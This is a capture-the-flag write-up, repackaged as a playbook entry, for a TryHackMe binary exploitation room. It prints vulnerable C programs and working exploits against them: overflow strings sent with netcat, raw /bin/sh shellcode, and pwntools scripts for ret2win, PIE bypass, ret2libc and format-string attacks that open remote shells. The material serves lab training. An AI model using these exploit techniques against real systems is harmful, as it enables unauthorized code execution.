# TryPwnMe - One

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-64D4F5A54D0FB529`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/trypwnmeone.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/trypwnmeone.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `ret2libc`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Code provided: TLDR: the admin variable needs to be changed from 0x0 to 0x1, and there is a basic overflow out of a 16 byte buffer (0x10). This can be solved with the following command:

## Concept

Code provided: TLDR: the admin variable needs to be changed from 0x0 to 0x1, and there is a basic overflow out of a 16 byte buffer (0x10). This can be solved with the following command:

## Objective

Reproduce the documented solution for TryPwnMe - One and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Task 3
- Task 3 (command 2)
- Task 4
- Task 4 (command 2)

## Tools

netcat, python, pwntools, gdb, checksec, objdump, strings, file

## Phases

### analysis: Task 3

Code provided: TLDR: the admin variable needs to be changed from 0x0 to 0x1, and there is a basic overflow out of a 16 byte buffer (0x10). This can be solved with the following command:

```c
int main(){
    setup();
    banner();
    int admin = 0;
    char buf[0x10];

    puts("PLease go ahead and leave a comment :");
    gets(buf);

    if (admin){
        const char* filename = "flag.txt";
        FILE* file = fopen(filename, "r");
        char ch;
        while ((ch = fgetc(file)) != EOF) {
            putchar(ch);
    }
    fclose(file);
    }

    else{
        puts("Bye bye\n");
        exit(1);
    }
}
```

### analysis: Task 3 (command 2)

Code provided: TLDR: the admin variable needs to be changed from 0x0 to 0x1, and there is a basic overflow out of a 16 byte buffer (0x10). This can be solved with the following command:

```bash
echo -e "AAAAAAAABBBBBBBBCCCCCCCCDDDDDDDDEEEEEEEE\x1\x1\x1\x1\x1\x1\x1\x1" | nc [TARGETIP] 9003
```

### analysis: Task 4

Code: Same as before. 0x59 is 'Y': Here I did what I suggested for the previous task, and didn't bother finding the offset. Instead I just threw lots of 'Y's at it until it worked.

```c
int read_flag(){
        const char* filename = "flag.txt";
        FILE* file = fopen(filename, "r");
        if(!file){
            puts("the file flag.txt is not in the current directory, please contact support\n");
            exit(1);
        }
        char ch;
        while ((ch = fgetc(file)) != EOF) {
        putchar(ch);
    }
    fclose(file);
}

int main(){
    
    setup();
    banner();
    int admin = 0;
    int guess = 1;
    int check = 0;
    char buf[64];

    puts("Please Go ahead and leave a comment :");
    gets(buf);

    if (admin==0x59595959){
            read_flag();
    }

    else{
        puts("Bye bye\n");
        exit(1);
    }
}
```

### analysis: Task 4 (command 2)

Code: Same as before. 0x59 is 'Y': Here I did what I suggested for the previous task, and didn't bother finding the offset. Instead I just threw lots of 'Y's at it until it worked.

```bash
echo -e "YYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYY" | nc {target_ip} 9004
```

### analysis: Task 5

Code: This is whats called a shellcode runner, and isn't really a challenge (assuming you know what shellcode is). I used a simple shell code from here on shellstorm: https://shell-storm.org/shellcode/files/shellcode-806.html Note the use of cat here, for the first time. We are opening a shell, and we want to copy the stdout of that shell to the stdout of our interface. Cat does this: it will read output from the shell and echo it back to us; also cat has the notable feature that when run withou

```c
int main(){
    setup();
    banner();
    char *buf[128];   

    puts("\nGive me your shell, and I will execute it: ");
    read(0,buf,sizeof(buf));
    puts("\nExecuting Spell...\n");

    ( ( void (*) () ) buf) ();

}
```

**Expected:** { echo -e "\x31\xc0\x48\xbb\xd1\x9d\x96\x91\xd0\x8c\x97\xff\x48\xf7\xdb\x53\x54\x5f\x99\x52\x57\x54\x5e\xb0\x3b\x0f\x05"; cat; } | nc {target_ip} 9005

### analysis: Task 6

Code: This is called a "ret2win" in pwn circles, and basically requires you to override the return address saved on the stack (from the call to vuln, but it would also have worked if you were just in main as main itself is called by other code) so that when the function returns, instead of going back to its calling location it moves to this 'win' function (literally called 'win' here). It only works if the binary has been compiled as a non-PIE (position independant executable) - meaning that whe

```c
int win(){

    system("/bin/sh");
}

void vuln(){
    char *buf[0x20];
    puts("Return to where? : ");
    read(0, buf, 0x200);
    puts("\nok, let's go!\n");
}

int main(){
    setup();
    vuln();
}
```

**Expected:** { echo -e "AAAAAAAAAAAAAAAABBBBBBBBBBBBBBBBCCCCCCCCCCCCCCCCDDDDDDDDDDDDDDDDEEEEEEEEEEEEEEEEFFFFFFFFFFFFFFFFGGGGGGGGGGGGGGGGAAAAAAAAAAAAAAAABBBBBBBBBBBBBBBBCCCCCCCCCCCCCCCCDDDDDDDDDDDDDDDDEEEEEEEEEEEEEEEEFFFFFFFFFFFFFFFFGGGGGGGGGGGGGGGGAAAAAAAAAAAAAAAABBBBBBBBBBBBBBBBCCCCCCCC\x1a\x10\x40\x00\x00\x00\x00\x00\xdd\x11\x40\x00\x00\x00\x00\x00"; cat; } | nc {target_ip} 9006

### analysis: Task 7

First requiring pwntools. Code: This is another ret2win (with win here being a shell) but this is a PIE executable, meaning its base address is randomised. Helpfully the function prints out the address of its own function for you, which is called a 'leak' in pwn circles. This allows us to bypass the PIE protection: 1. we can ahead of time find the address of both vuln and win. 2. we read the leak as the program is running, and subtract the address of vuln from it to get the base address. 3. we t

```c
int win(){
    system("/bin/sh\0");
}

void vuln(){
    char *buf[0x20];
    printf("I can give you a secret %llx\n", &vuln);
    puts("Where are we going? : ");
    read(0, buf, 0x200);
    puts("\nok, let's go!\n");
}

int main(){
    setup();
    banner();
    vuln();
}
```

### analysis: Task 7 (command 2)

First requiring pwntools. Code: This is another ret2win (with win here being a shell) but this is a PIE executable, meaning its base address is randomised. Helpfully the function prints out the address of its own function for you, which is called a 'leak' in pwn circles. This allows us to bypass the PIE protection: 1. we can ahead of time find the address of both vuln and win. 2. we read the leak as the program is running, and subtract the address of vuln from it to get the base address. 3. we t

```python
from pwn import *

p = remote('{target_ip}, 9007') # process("./random")

p.readuntil(b"give you a secret ");
read_addr = p.readline()
read_addr = read_addr.strip()
read_addr = int(read_addr, 16)

target_addr = read_addr - 265
target_addr = p64(target_addr)

ret_address = read_addr - 767
ret_address = p64(ret_address)

p.clean()

padding = b"A" * 264
payload = padding + ret_address + target_addr

p.sendline(payload)
p.interactive()
```

### analysis: Task 8

Code: This actually took me the longest to solve, because I didn't recognise what it was, actually two things: its a 'ret2plt' and a 'ret2libc' (though a ret2plt is basically always a ret2libc as well). A ret2libc is when you don't have any win function, or way of running shell code etc, but since almost all binaries use libc and libc contains both the system function and a string in it somewhere like /bin/sh, you can set up your stack with the address of system and the address of the string and

```c
void vuln(){
    char *buf[0x20];
    puts("Again? Where this time? : ");
    read(0, buf, 0x200);
    puts("\nok, let's go!\n");
    }

int main(){
    setup();
    vuln();

}
```

### analysis: Task 8 (command 2)

Code: This actually took me the longest to solve, because I didn't recognise what it was, actually two things: its a 'ret2plt' and a 'ret2libc' (though a ret2plt is basically always a ret2libc as well). A ret2libc is when you don't have any win function, or way of running shell code etc, but since almost all binaries use libc and libc contains both the system function and a string in it somewhere like /bin/sh, you can set up your stack with the address of system and the address of the string and

```python
from pwn import *

# p = process("./thelibrarian")
# gdb.attach(p)
p = remote('{target_ip}', 9008)

p.clean()

binary = ELF('./thelibrarian')
libc = ELF('./libc.so.6')

puts_plt = binary.plt['puts']
puts_got = binary.got['puts']
main_addr = binary.symbols['main']

rop = ROP(binary)
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0] # could be prefound, but bah
ret_gadget = rop.find_gadget(['ret'])[0]

offset = 264

payload = b'A' * offset
payload += p64(pop_rdi)
payload += p64(puts_got)
payload += p64(puts_plt)
payload += p64(main_addr)

p.sendline(payload)
p.recvuntil(b"let's go!\n\n")

puts_leak = u64(p.recvline().strip().ljust(8, b'\x00'))
puts_offset = libc.symbols['puts']
libc_base = puts_leak - puts_offset
system_addr = libc_base + libc.symbols['system']
exit_addr = libc_base + libc.symbols['exit']
bin_sh_addr = libc_base + next(libc.search(b'/bin/sh'))

p.clean()

payload = b'A' * offset
payload += p64(pop_rdi)
payload += p64(bin_sh_addr)
payload += p64(ret_gadget)  
payload += p64(system_addr)
payload += p64(exit_addr) # not really required

p.sendline(payload)
p.interactive()
```

### analysis: Task 9

Code: In comparison, much easier than 8 largely due to pwntools being a boss. This is called a 'format string exploit', because for reasons only known to the ancient C library authors that have made all of infosec possible (🫡), printf (where you print strings with %s, numbers with %d, etc) includes %n which *writes* to a target memory location the 'number of bytes read so far'. Since addresses are just numbers, if you can find a target address and then manipulate the format string to read that m

```c
int win(){

    system("/bin/sh\0");

}

int main(){

    setup();

    banner();

    char *username[32];

    puts("Please provide your username\n");

    read(0,username,sizeof(username));

    puts("Thanks! ");

    printf(username);

    puts("\nbye\n");

    exit(1);    

}
```

**Expected:** return address of the function with a new address and hijack exectution, here with a classic ret2win.

### analysis: Task 9 (command 2)

Code: In comparison, much easier than 8 largely due to pwntools being a boss. This is called a 'format string exploit', because for reasons only known to the ancient C library authors that have made all of infosec possible (🫡), printf (where you print strings with %s, numbers with %d, etc) includes %n which *writes* to a target memory location the 'number of bytes read so far'. Since addresses are just numbers, if you can find a target address and then manipulate the format string to read that m

```python
from pwn import *

p = remote('{target_ip}',9009)
# p = process()

elf = context.binary = ELF('./notspecified')

p.clean()

payload = fmtstr_payload(6, {elf.got['puts'] : elf.sym['win']})
p.sendline(payload)

p.clean()
p.interactive()
```

**Expected:** return address of the function with a new address and hijack exectution, here with a classic ret2win.

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/trypwnmeone.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/trypwnmeone.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
